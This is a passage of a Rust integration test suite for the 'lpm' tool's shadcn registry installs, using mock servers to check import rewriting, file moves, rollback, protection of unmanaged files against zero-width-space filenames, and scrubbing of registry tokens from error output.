        .env("PRIV_TOK", "sec-echo-777")
        .args([
            "add",
            "@priv/echo",
            "--allow-registry-env",
            &allow_flag,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!echo_out.status.success());
    assert!(!String::from_utf8_lossy(&echo_out.stderr).contains("sec-echo-777"));

    // 2. Directory-case canonicalization reinstall must NOT delete `CustomDir/b.tsx`.
    let dc_url = format!("{}/r/dircase.json", shadcn_server.uri());
    lpm(&project)
        .args(["add", &dc_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    std::fs::remove_dir_all(project.path().join("CustomDir")).unwrap();
    lpm(&project)
        .args(["add", &dc_url, "--yes", "--no-install-deps", "--no-skills"])
        .assert()
        .success();
    assert!(project.file_exists("CustomDir/a.tsx"));
    assert!(
        project.file_exists("CustomDir/b.tsx") || project.file_exists("customdir/b.tsx"),
        "Pass 2 must not delete freshly written CustomDir/b.tsx after directory-case canonicalization"
    );

    // 3. Two-pass shared destination preservation never swaps `b/two.ts` with renamed `z/one-new.ts`.
    lpm(&project)
        .args([
            "add",
            "@t/shared-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(project.read_file("b/two.ts"), "export const TWO = 2;\n");
    lpm(&project)
        .args([
            "add",
            "@t/shared-dup",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project.read_file("b/two.ts"),
        "export const TWO = 2;\n",
        "b/two.ts content must not be swapped with z/one-new.ts"
    );
    assert_eq!(
        project.read_file("z/one-new.ts"),
        "export const ONE_NEW = 11;\n"
    );

    // 4. Exact alias `foo` vs `foo/index` + `./foo/`, `.`, and `../..` rewrite accurately.
    lpm(&project)
        .args([
            "add",
            "@t/barrel",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let consumer = project.read_file("src/components/ui/consumer.tsx");
    assert!(
        consumer.contains(r#"FooFile } from "~/components/ui/group/foo""#),
        "{consumer}"
    );
    assert!(
        consumer.contains(r#"FooDir } from "~/components/ui/group/foo/index""#),
        "{consumer}"
    );
    assert!(
        consumer.contains(r#"FooReg } from "~/components/ui/group/foo""#),
        "{consumer}"
    );
    assert!(
        consumer.contains(r#"FooSlash } from "~/components/ui/group/foo/index""#),
        "{consumer}"
    );
    let leaf = project.read_file("src/hooks/ui/foo/leaf.tsx");
    assert!(
        leaf.contains(r#"FooDir } from "~/components/ui/group/foo/index""#),
        "{leaf}"
    );
    assert!(
        leaf.contains(r#"RootIdx } from "~/lib/index""#),
        "multi-level `../..` must resolve to root index.ts at ~/lib/index, got: {leaf}"
    );
}

#[tokio::test]
async fn shadcn_exact_and_relative_imports_preserve_js_extensions_trailing_slashes_and_shadowed_indexes()
 {
    let shadcn_server = MockServer::start().await;

    // 1. Explicit `.mjs`, `.cjs`, `.mts` (`.mjs` specifier), `.js` extensions preserved on exact & registry rewrites.
    Mock::given(method("GET"))
        .and(path("/r/exts.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "exts",
            "type": "registry:block",
            "files": [
                { "path": "lib/worker.mjs", "type": "registry:lib", "content": "export const w = 1;\n" },
                { "path": "lib/data.cjs", "type": "registry:lib", "content": "module.exports = { d: 2 };\n" },
                { "path": "lib/typed.mts", "type": "registry:lib", "content": "export const t = 3;\n" },
                { "path": "hooks/use-x/index.ts", "type": "registry:hook", "content": "export const useX = () => 4;\n" },
                {
                    "path": "ui/entry.tsx",
                    "type": "registry:ui",
                    "content": "import { w } from \"@/lib/worker.mjs\";\nimport d from \"@/lib/data.cjs\";\nimport { t } from \"@/lib/typed.mjs\";\nimport { w2 } from \"@/registry/new-york/lib/worker.mjs\";\nimport { useX } from \"@/hooks/use-x/index.js\";\nexport const Entry = () => [w, d, t, w2, useX];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Trailing-slash alias imports & shadowed sibling `foo.tsx` vs `foo/index.tsx`.
    Mock::given(method("GET"))
        .and(path("/r/shadowed.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "shadowed",
            "type": "registry:block",
            "files": [
                { "path": "ui/unrelated.tsx", "type": "registry:ui", "target": "@ui/group/foo.tsx", "content": "export const SiblingFile = 1;\n" },
                { "path": "ui/barrel/index.tsx", "type": "registry:ui", "target": "@ui/group/foo/index.tsx", "content": "export const BarrelDir = 2;\n" },
                {
                    "path": "ui/use-barrel.tsx",
                    "type": "registry:ui",
                    "content": "import { A } from \"./barrel\";\nimport { B } from \"@/components/ui/barrel\";\nimport { C } from \"@/components/ui/barrel/\";\nimport { D } from \"@/registry/custom/ui/barrel/\";\nexport const Use = () => [A, B, C, D];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project_stock = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project_stock.write_file(
        "tsconfig.json",
        r#"{"compilerOptions":{"paths":{"@/*":["./src/*"]}}}"#,
    );
    project_stock.write_file(
        "components.json",
        &json!({
            "style": "new-york-v4",
            "tsx": true,
            "aliases": {
                "components": "@/components",
                "utils": "@/lib/utils",
                "ui": "@/components/ui",
                "lib": "@/lib",
                "hooks": "@/hooks"
            },
            "registries": { "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }
        })
        .to_string(),
    );
    lpm(&project_stock)
        .args([
            "add",
            "@t/exts",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let entry = project_stock.read_file("src/components/ui/entry.tsx");
    assert!(entry.contains(r#"w } from "@/lib/worker.mjs""#), "{entry}");
    assert!(entry.contains(r#"d from "@/lib/data.cjs""#), "{entry}");
    assert!(entry.contains(r#"t } from "@/lib/typed.mjs""#), "{entry}");
    assert!(entry.contains(r#"w2 } from "@/lib/worker.mjs""#), "{entry}");
    assert!(
        entry.contains(r#"useX } from "@/hooks/use-x/index.js""#),
        "{entry}"
    );

    let project_shadow = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project_shadow,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project_shadow)
        .args([
            "add",
            "@t/shadowed",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let use_barrel = project_shadow.read_file("src/components/ui/use-barrel.tsx");
    assert!(
        use_barrel.contains(r#"A } from "~/components/ui/group/foo/index""#),
        "implicit ./barrel shadowed by group/foo.tsx must emit /index: {use_barrel}"
    );
    assert!(
        use_barrel.contains(r#"B } from "~/components/ui/group/foo/index""#),
        "alias @/components/ui/barrel shadowed by group/foo.tsx must emit /index: {use_barrel}"
    );
    assert!(
        use_barrel.contains(r#"C } from "~/components/ui/group/foo/index""#),
        "trailing-slash alias @/components/ui/barrel/ must resolve to group/foo/index: {use_barrel}"
    );
    assert!(
        use_barrel.contains(r#"D } from "~/components/ui/group/foo/index""#),
        "trailing-slash registry alias must resolve to group/foo/index: {use_barrel}"
    );
}

#[tokio::test]
async fn shadcn_intermediate_local_spelling_rollback_and_invisible_char_unmanaged_file_protection()
{
    let shadcn_server = MockServer::start().await;

    // 1. Intermediate local spelling rollback (`foo.tsx` -> local `FOO.tsx` -> upstream `Foo.tsx` failing dep).
    Mock::given(method("GET"))
        .and(path("/r/inter.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "inter",
            "type": "registry:ui",
            "files": [{ "path": "ui/foo.tsx", "type": "registry:ui", "content": "export const Foo = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/inter.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "inter",
            "type": "registry:ui",
            "dependencies": ["missing-inter-rollback-dep@1.0.0"],
            "files": [{ "path": "ui/Foo.tsx", "type": "registry:ui", "content": "export const Foo = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Invisible-char filename (`foo\u{200b}.ts`) deleted while user has distinct `foo.ts` with identical bytes.
    Mock::given(method("GET"))
        .and(path("/r/zwsp.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "zwsp",
            "type": "registry:ui",
            "files": [{ "path": "ui/foo\u{200b}.ts", "type": "registry:ui", "content": "export const Same = 1;\n" }]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/zwsp.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "zwsp",
            "type": "registry:ui",
            "files": [{ "path": "ui/foo.ts", "type": "registry:ui", "content": "export const Overwritten = 2;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // Case 1: Rollback restores local spelling `FOO.tsx` and original bytes.
    let npm_server = MockServer::start().await;
    Mock::given(method("GET"))
        .and(path("/missing-inter-rollback-dep"))
        .respond_with(ResponseTemplate::new(404))
        .mount(&npm_server)
        .await;
    let project_inter = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_inter, json!({}));
    let inter_url = format!("{}/r/inter.json", shadcn_server.uri());
    lpm(&project_inter)
        .args([
            "add",
            &inter_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::rename(
        project_inter.path().join("src/components/ui/foo.tsx"),
        project_inter.path().join("src/components/ui/FOO.tsx"),
    )
    .unwrap();
    let fail = lpm(&project_inter)
        .args([
            "add",
            &inter_url,
            "--registry",
            &npm_server.uri(),
            "--yes",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!fail.status.success());
    let entries: Vec<String> = std::fs::read_dir(project_inter.path().join("src/components/ui"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().into_owned())
        .collect();
    assert!(
        entries.contains(&"FOO.tsx".to_string()),
        "rollback must preserve user's intermediate local spelling FOO.tsx, got: {entries:?}"
    );
    assert_eq!(
        project_inter.read_file("src/components/ui/FOO.tsx"),
        "export const Foo = 1;\n"
    );

    // Case 2: Deleting `foo\u{200b}.ts` must NEVER let an update hijack unmanaged user `foo.ts`.
    let project_zwsp = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(&project_zwsp, json!({}));
    let zwsp_url = format!("{}/r/zwsp.json", shadcn_server.uri());
    lpm(&project_zwsp)
        .args([
            "add",
            &zwsp_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    project_zwsp.write_file("src/components/ui/foo.ts", "export const Same = 1;\n");
    std::fs::remove_file(project_zwsp.path().join("src/components/ui/foo\u{200b}.ts")).unwrap();
    lpm(&project_zwsp)
        .args([
            "add",
            &zwsp_url,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project_zwsp.read_file("src/components/ui/foo.ts"),
        "export const Same = 1;\n",
        "unmanaged user foo.ts must not be overwritten without --force"
    );
    lpm(&project_zwsp)
        .args(["remove", &zwsp_url])
        .assert()
        .success();
    assert!(
        project_zwsp.file_exists("src/components/ui/foo.ts"),
        "lpm remove must never delete unmanaged user foo.ts"
    );
}

#[tokio::test]
async fn shadcn_shared_explicit_target_moves_conflicting_fragment_query_and_parse_error_scrubbing()
{
    let shadcn_server = MockServer::start().await;

    // 1. Shared explicit target directory moves (`~/a/index.ts` -> `~/c/index.ts`, `@ui/v1/card.tsx` -> `@ui/v2/card.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/move-shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "move-shared",
            "type": "registry:ui",
            "files": [
                { "path": "tpl.ts", "type": "registry:file", "target": "~/a/index.ts", "content": "export const A = 1;\n" },
                { "path": "tpl.ts", "type": "registry:file", "target": "~/b/index.ts", "content": "export const B = 2;\n" },
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/v1/card.tsx", "content": "export const CardV1 = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/move-shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "move-shared",
            "type": "registry:ui",
            "files": [
                { "path": "tpl.ts", "type": "registry:file", "target": "~/c/index.ts", "content": "export const C = 3;\n" },
                { "path": "tpl.ts", "type": "registry:file", "target": "~/b/index.ts", "content": "export const B = 2;\n" },
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/v2/card.tsx", "content": "export const CardV2 = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/move-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "move-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/move-shared"],
            "files": [{ "path": "ui/par.tsx", "type": "registry:ui", "content": "export const P = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Conflicting `#fragment` + `?name=` selector.
    Mock::given(method("GET"))
        .and(path("/frag"))
        .and(query_param("name", "button"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "button",
            "type": "registry:ui",
            "files": [{ "path": "ui/button.tsx", "type": "registry:ui", "content": "export const Btn = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/frag"))
        .and(query_param("name", "card"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "card",
            "type": "registry:ui",
            "files": [{ "path": "ui/card.tsx", "type": "registry:ui", "content": "export const Card = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 3. Parse/validation errors echoing `${PRIV_TOK}` must be scrubbed; short `${REG_VER}=1` allows `login-01`.
    Mock::given(method("GET"))
        .and(path("/vault/sec-echo-888/bad-name.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "sec-echo-888!",
            "type": "registry:ui",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/vault/sec-echo-888/bad-type.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "sec-echo-888",
            "type": "registry:theme",
            "files": []
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/ver/login-01.json"))
        .and(query_param("v", "1"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "login-01",
            "type": "registry:ui",
            "files": [{ "path": "ui/login-01.tsx", "type": "registry:ui", "content": "export const Login = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({
            "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()),
            "@priv": format!("{}/vault/${{PRIV_TOK}}/{{name}}.json", shadcn_server.uri()),
            "@ver": format!("{}/ver/{{name}}.json?v=${{REG_VER}}", shadcn_server.uri())
        }),
    );

    // 1. Explicit target moves create `c/index.ts` and `v2/card.tsx` without hijacking old paths.
    lpm(&project)
        .args([
            "add",
            "@t/move-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/move-shared",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(project.read_file("c/index.ts"), "export const C = 3;\n");
    assert_eq!(project.read_file("b/index.ts"), "export const B = 2;\n");
    assert_eq!(
        project.read_file("src/components/ui/v2/card.tsx"),
        "export const CardV2 = 2;\n"
    );
    assert!(!project.file_exists("a/index.ts"));
    assert!(!project.file_exists("src/components/ui/v1/card.tsx"));

    // 2. Conflicting `#button` + `?name=card` rejected on both add and remove without deleting `button.tsx`.
    let frag_url = format!("{}/frag", shadcn_server.uri());
    lpm(&project)
        .args([
            "add",
            &format!("{frag_url}?name=button"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    let bad_add = lpm(&project)
        .args([
            "add",
            &format!("{frag_url}?name=card#button"),
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .output()
        .unwrap();
    assert!(!bad_add.status.success());
    let bad_rm = lpm(&project)
        .args(["remove", &format!("{frag_url}?name=card#button")])
        .output()
        .unwrap();
    assert!(!bad_rm.status.success());
    assert!(
        project.file_exists("src/components/ui/button.tsx"),
        "conflicting fragment+query remove must never delete button.tsx"
    );

    // 3. Parse/validation errors scrub secret; short `${REG_VER}=1` allows `login-01`.
    let port = shadcn_server.address().port();
    let allow_priv = format!("127.0.0.1:{port}:PRIV_TOK");
    let allow_ver = format!("127.0.0.1:{port}:REG_VER");
    for item in ["@priv/bad-name", "@priv/bad-type"] {
        let out = lpm(&project)
            .env("PRIV_TOK", "sec-echo-888")
            .args([
                "add",
                item,
                "--allow-registry-env",
                &allow_priv,
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .output()
            .unwrap();
        assert!(!out.status.success());
        let stderr = String::from_utf8_lossy(&out.stderr);
        assert!(
            !stderr.contains("sec-echo-888"),
            "parse/validation error for {item} leaked secret: {stderr}"
        );
    }
    lpm(&project)
        .env("REG_VER", "1")
        .args([
            "add",
            "@ver/login-01",
            "--allow-registry-env",
            &allow_ver,
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert!(project.file_exists("src/components/ui/login-01.tsx"));
}

#[tokio::test]
async fn shadcn_honors_upward_explicit_target_moves_and_does_not_migrate_deleted_zwsp_backups() {
    let shadcn_server = MockServer::start().await;

    // 1. Shared item moving explicit targets UP a directory (`@ui/v1/card.tsx` -> `@ui/card.tsx`,
    //    `~/a/b/index.ts` -> `~/b/index.ts`, `~/legacy/foo.ts` -> `~/foo.ts`,
    //    `lib/move.ts` -> `src/lib/move.ts`, `app/page.tsx` -> `src/app/page.tsx`).
    Mock::given(method("GET"))
        .and(path("/r/up-shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "up-shared",
            "type": "registry:ui",
            "files": [
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/v1/card.tsx", "content": "export const Card = 1;\n" },
                { "path": "idx.ts", "type": "registry:file", "target": "~/a/b/index.ts", "content": "export const Idx = 1;\n" },
                { "path": "foo.ts", "type": "registry:file", "target": "~/legacy/foo.ts", "content": "export const Foo = 1;\n" },
                { "path": "move.ts", "type": "registry:file", "target": "lib/move.ts", "content": "export const Move = 1;\n" },
                { "path": "page.tsx", "type": "registry:page", "target": "app/page.tsx", "content": "export default function Page() { return 1; }\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/up-shared.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "up-shared",
            "type": "registry:ui",
            "files": [
                { "path": "card.tsx", "type": "registry:ui", "target": "@ui/card.tsx", "content": "export const Card = 2;\n" },
                { "path": "idx.ts", "type": "registry:file", "target": "~/b/index.ts", "content": "export const Idx = 2;\n" },
                { "path": "foo.ts", "type": "registry:file", "target": "~/foo.ts", "content": "export const Foo = 2;\n" },
                { "path": "move.ts", "type": "registry:file", "target": "src/lib/move.ts", "content": "export const Move = 2;\n" },
                { "path": "page.tsx", "type": "registry:page", "target": "src/app/page.tsx", "content": "export default function Page() { return 2; }\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/up-par.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "up-par",
            "type": "registry:ui",
            "registryDependencies": ["@t/up-shared"],
            "files": [{ "path": "ui/par.tsx", "type": "registry:ui", "content": "export const Par = 1;\n" }]
        })))
        .mount(&shadcn_server)
        .await;

    // 2. Deleted overwrite-tracked `foo\u{200b}.ts` must NOT transfer its backup onto `foo.ts`.
    Mock::given(method("GET"))
        .and(path("/r/zwsp-item.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "zwsp-item",
            "type": "registry:ui",
            "files": [
                { "path": "ui/foo\u{200b}.ts", "type": "registry:ui", "content": "export const ZwspV1 = 1;\n" }
            ]
        })))
        .up_to_n_times(1)
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/zwsp-item.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "zwsp-item",
            "type": "registry:ui",
            "files": [
                { "path": "ui/foo.ts", "type": "registry:ui", "content": "export const PlainV2 = 2;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );

    lpm(&project)
        .args([
            "add",
            "@t/up-par",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    lpm(&project)
        .args([
            "add",
            "@t/up-shared",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/card.tsx"),
        "export const Card = 2;\n"
    );
    assert!(!project.file_exists("src/components/ui/v1/card.tsx"));
    assert_eq!(project.read_file("b/index.ts"), "export const Idx = 2;\n");
    assert!(!project.file_exists("a/b/index.ts"));
    assert_eq!(project.read_file("foo.ts"), "export const Foo = 2;\n");
    assert!(!project.file_exists("legacy/foo.ts"));
    assert_eq!(
        project.read_file("src/lib/move.ts"),
        "export const Move = 2;\n"
    );
    assert!(!project.file_exists("lib/move.ts"));
    assert_eq!(
        project.read_file("src/app/page.tsx"),
        "export default function Page() { return 2; }\n"
    );
    assert!(!project.file_exists("app/page.tsx"));

    let state: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        state["packages"]["@t/up-shared"]["slotPaths"]["ui"].as_str(),
        Some("src/components/ui"),
        "slotPaths.ui must not be poisoned by an old intra-slot subdir: {state}"
    );

    // 2. Deleted ZWSP overwrite backup must not migrate to plain `foo.ts`.
    project.write_file(
        "src/components/ui/foo\u{200b}.ts",
        "export const UserOrigZwsp = true;\n",
    );
    lpm(&project)
        .args([
            "add",
            "@t/zwsp-item",
            "--force",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    std::fs::remove_file(project.path().join("src/components/ui/foo\u{200b}.ts")).unwrap();
    lpm(&project)
        .args([
            "add",
            "@t/zwsp-item",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();
    assert_eq!(
        project.read_file("src/components/ui/foo.ts"),
        "export const PlainV2 = 2;\n"
    );
    let state2: serde_json::Value =
        serde_json::from_str(&project.read_file("lpm-sources.json")).unwrap();
    assert_eq!(
        state2["packages"]["@t/zwsp-item"]["files"]["src/components/ui/foo.ts"]["action"].as_str(),
        Some("create"),
        "foo.ts must be tracked as create, not overwrite inherited from deleted foo\\u200b.ts: {state2}"
    );
    lpm(&project)
        .args(["remove", "@t/zwsp-item"])
        .assert()
        .success();
    assert!(
        !project.file_exists("src/components/ui/foo.ts"),
        "removing zwsp-item must delete foo.ts rather than materializing foo\\u200b.ts's backup"
    );
}

#[tokio::test]
async fn shadcn_rewrites_explicit_extensions_same_stem_modules_shadowed_relative_barrels_and_utils_aliases()
 {
    let shadcn_server = MockServer::start().await;

    // 1. Barrel moves + extension reconciliation + same-stem `.mjs`/`.cjs` + shadowed relative barrel + utils alias.
    Mock::given(method("GET"))
        .and(path("/r/ext-graph.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "ext-graph",
            "type": "registry:block",
            "registryDependencies": ["@t/both-file"],
            "files": [
                { "path": "lib/foo.ts", "type": "registry:lib", "target": "@lib/foo/index.ts", "content": "export const Foo = 1;\n" },
                { "path": "lib/w.mjs", "type": "registry:lib", "target": "@lib/w.js", "content": "export const W = 1;\n" },
                { "path": "lib/worker.mjs", "type": "registry:lib", "target": "@lib/esm/worker.mjs", "content": "export const Esm = 1;\n" },
                { "path": "lib/worker.cjs", "type": "registry:lib", "target": "@lib/cjs/worker.cjs", "content": "module.exports = { Cjs: 1 };\n" },
                { "path": "ui/onlydir/index.tsx", "type": "registry:ui", "target": "@ui/relocated/onlydir/index.tsx", "content": "export const OnlyDir = 1;\n" },
                { "path": "ui/both/index.tsx", "type": "registry:ui", "content": "export const BothDir = 1;\n" },
                { "path": "ui/barrel/index.tsx", "type": "registry:ui", "content": "export const BarrelDir = 1;\n" },
                { "path": "ui/shadow.tsx", "type": "registry:ui", "target": "@ui/barrel.tsx", "content": "export const BarrelFile = 1;\n" },
                {
                    "path": "lib/use-lib.ts",
                    "type": "registry:lib",
                    "content": "import { Foo as A } from \"@/lib/foo.js\";\nimport { Foo as B } from \"./foo.js\";\nimport { W as W1 } from \"@/lib/w.mjs\";\nimport { W as W2 } from \"./w.mjs\";\nimport { Esm as E1 } from \"./worker.mjs\";\nimport { Esm as E2 } from \"@/lib/worker.mjs\";\nimport { Cjs as C1 } from \"./worker.cjs\";\nimport { Cjs as C2 } from \"@/lib/worker.cjs\";\nimport { cn as U1 } from \"@/lib/utils.js\";\nimport { cn as U2 } from \"@/registry/custom/lib/utils.js\";\nimport { idx as UiRoot } from \"@/registry/custom/ui/\";\nexport const UseLib = [A, B, W1, W2, E1, E2, C1, C2, U1, U2, UiRoot];\n"
                },
                {
                    "path": "ui/use-ui.tsx",
                    "type": "registry:ui",
                    "content": "import { BarrelDir } from \"./barrel\";\nimport { ExtFile } from \"./onlydir.js\";\nimport { ExtAlias } from \"@/components/ui/onlydir.js\";\nimport { BothFile } from \"@/components/ui/both.js\";\nexport const UseUi = [BarrelDir, ExtFile, ExtAlias, BothFile];\n"
                }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/both-file.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "both-file",
            "type": "registry:ui",
            "files": [
                { "path": "ui/both.tsx", "type": "registry:ui", "target": "@ui/custom/both.tsx", "content": "export const BothFile = 1;\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;
    Mock::given(method("GET"))
        .and(path("/r/utils-idx.json"))
        .respond_with(ResponseTemplate::new(200).set_body_json(json!({
            "name": "utils-idx",
            "type": "registry:block",
            "files": [
                { "path": "lib/utils.ts", "type": "registry:lib", "target": "@lib/utils/index.ts", "content": "export const cn = () => '';\n" },
                { "path": "ui/btn.tsx", "type": "registry:ui", "content": "import { cn } from \"@/lib/utils.js\";\nexport const Btn = () => cn();\n" }
            ]
        })))
        .mount(&shadcn_server)
        .await;

    let project = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    project.write_file(
        "tsconfig.json",
        r#"{ "compilerOptions": { "paths": { "~/*": ["./src/*"] } } }"#,
    );
    project.write_file(
        "components.json",
        &serde_json::to_string_pretty(&json!({
            "style": "new-york",
            "aliases": {
                "components": "~/components",
                "ui": "~/components/ui",
                "utils": "~/shared/cn",
                "lib": "~/lib",
                "hooks": "~/hooks"
            },
            "registries": {
                "@t": format!("{}/r/{{name}}.json", shadcn_server.uri())
            }
        }))
        .unwrap(),
    );

    lpm(&project)
        .args([
            "add",
            "@t/ext-graph",
            "--yes",
            "--no-install-deps",
            "--no-skills",
        ])
        .assert()
        .success();

    let use_lib = project.read_file("src/lib/use-lib.ts");
    assert!(
        use_lib.contains(r#"Foo as A } from "~/lib/foo/index.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"Foo as B } from "~/lib/foo/index.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"W as W1 } from "~/lib/w.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"W as W2 } from "~/lib/w.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"Esm as E1 } from "~/lib/esm/worker.mjs""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"Esm as E2 } from "~/lib/esm/worker.mjs""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"Cjs as C1 } from "~/lib/cjs/worker.cjs""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"Cjs as C2 } from "~/lib/cjs/worker.cjs""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"cn as U1 } from "~/shared/cn.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"cn as U2 } from "~/shared/cn.js""#),
        "{use_lib}"
    );
    assert!(
        use_lib.contains(r#"idx as UiRoot } from "~/components/ui/index""#),
        "{use_lib}"
    );

    let use_ui = project.read_file("src/components/ui/use-ui.tsx");
    assert!(
        use_ui.contains(r#"BarrelDir } from "~/components/ui/barrel/index""#),
        "shadowed relative barrel import must rewrite to explicit /index: {use_ui}"
    );
    assert!(
        use_ui.contains(r#"ExtFile } from "./onlydir.js""#),
        "explicit-extension relative import must not hit relocated dir barrel: {use_ui}"
    );
    assert!(
        use_ui.contains(r#"ExtAlias } from "~/components/ui/onlydir.js""#),
        "explicit-extension alias import must not hit relocated dir barrel: {use_ui}"
    );
    assert!(
        use_ui.contains(r#"BothFile } from "~/components/ui/custom/both.js""#),
        "explicit-extension alias import must resolve to dependency's file target rather than item's own dir barrel: {use_ui}"
    );

    // 2. `utils` remapped to `utils/index.ts` preserves `/index.js`.
    let project_utils = TempProject::empty(r#"{"name":"app","version":"1.0.0"}"#);
    write_shadcn_project_configs(
        &project_utils,
        json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
    );
    lpm(&project_utils)
        .args([
            "add",
